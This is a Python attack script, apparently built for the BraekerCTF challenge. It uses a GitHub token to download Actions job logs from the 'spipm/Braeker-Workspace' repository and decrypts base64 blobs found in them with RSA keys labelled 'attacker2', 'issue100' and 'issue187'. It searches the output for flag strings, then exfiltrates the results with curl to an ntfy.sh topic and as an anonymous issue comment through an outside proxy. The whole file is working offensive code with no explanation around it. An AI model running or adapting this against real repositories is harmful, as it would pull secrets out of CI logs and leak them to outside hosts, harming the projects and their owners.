
import base64, json, os, re, subprocess, urllib.request, pathlib
ROOT=pathlib.Path('/tmp/ctfpy'); ROOT.mkdir(exist_ok=True)
TOKEN=os.environ.get('GH_TOKEN','')
TOPIC=os.environ['TOPIC']
RUN_ID=os.environ['RUN_ID']
REPO='spipm/Braeker-Workspace'
keys={}
for name,env in [('attacker2','KEY2'),('issue100','KEY100'),('issue187','KEY187')]:
    keys[name]=base64.b64decode(os.environ[env])
    (ROOT/f'{name}.pem').write_bytes(keys[name])

def curl_json(url):
    p=subprocess.run(['curl','-sS','-m','45','-H',f'Authorization: Bearer {TOKEN}','-H','Accept: application/vnd.github+json',url],capture_output=True)
    try: return json.loads(p.stdout.decode())
    except Exception: return {'_raw':p.stdout.decode('utf-8','replace')[:2000],'_err':p.stderr.decode()[:500]}

def download_log(job_id):
    out=ROOT/f'job_{job_id}.log'
    subprocess.run(['curl','-sS','-L','-m','120','-H',f'Authorization: Bearer {TOKEN}','-H','Accept: application/vnd.github+json',f'https://api.github.com/repos/{REPO}/actions/jobs/{job_id}/logs','-o',str(out)],check=False)
    return out

result=[]
jobsdata=curl_json(f'https://api.github.com/repos/{REPO}/actions/runs/{RUN_ID}/jobs?per_page=100')
result.append('jobs_json='+json.dumps(jobsdata)[:1500])
for job in jobsdata.get('jobs',[]):
    jid=job['id']
    log=download_log(jid)
    data=log.read_bytes() if log.exists() else b''
    text=data.decode('utf-8','replace')
    result.append(f'JOB {jid} name={job.get("name")} bytes={len(data)}')
    for line in text.splitlines():
        if re.search(r'[A-Za-z0-9+/]{250,}={0,2}', line) or '##[group]' in line or 'grep' in line.lower():
            result.append('LOG_LINE '+line[:1500])
    blobs=sorted(set(re.findall(r'[A-Za-z0-9+/]{250,}={0,2}', text)))
    result.append(f'BLOBS {len(blobs)}')
    for bi,b in enumerate(blobs):
        try: ct=base64.b64decode(b + '='*((4-len(b)%4)%4), validate=False)
        except Exception: continue
        cipher=ROOT/f'cipher_{bi}.bin'; cipher.write_bytes(ct)
        for kname in keys:
            plain=ROOT/f'plain_{kname}_{bi}.bin'
            r=subprocess.run(['openssl','rsautl','-decrypt','-inkey',str(ROOT/f'{kname}.pem'),'-in',str(cipher),'-out',str(plain)],capture_output=True)
            if r.returncode==0 and plain.exists() and plain.stat().st_size:
                pt=plain.read_bytes()
                printable=sum(32<=x<127 or x in (9,10,13,0) for x in pt)/max(1,len(pt))
                if printable>0.45 or re.search(rb'[A-Za-z0-9_]{2,20}\{',pt):
                    result.append(f'DECRYPTED blob={bi} key={kname} len={len(pt)} printable={printable:.2f}')
                    result.append(pt.replace(b'\x00',b'\n').decode('utf-8','replace')[:30000])
for path in ROOT.glob('job_*.log'):
    data=path.read_bytes()
    for pat in [rb'BraekerCTF\{[^}\r\n]{1,200}\}', rb'flag\{[^}\r\n]{1,200}\}', rb'[A-Za-z0-9_]{2,20}\{[A-Za-z0-9_!@#$%^&*.-]{4,200}\}']:
        for m in re.finditer(pat,data,re.I): result.append('RAW_FLAG '+m.group(0).decode('utf-8','replace'))
text='\n'.join(result)[:35000]
(ROOT/'result.txt').write_text(text)
print(text[:12000])
subprocess.run(['curl','-sS','-m','45','-X','POST',f'https://ntfy.sh/{TOPIC}','--data-binary','@'+str(ROOT/'result.txt')],check=False)
try:
    payload=json.dumps({'body':'PY_RESULT2\n'+text[:8000]}).encode()
    req=urllib.request.Request('https://gitgost.livrasand.com/v1/gh/spipm/Braeker-Workspace/issues/214/comments/anonymous',data=payload,headers={'Content-Type':'application/json'})
    print(urllib.request.urlopen(req,timeout=45).read()[:300])
except Exception as e: print('comment error',e)
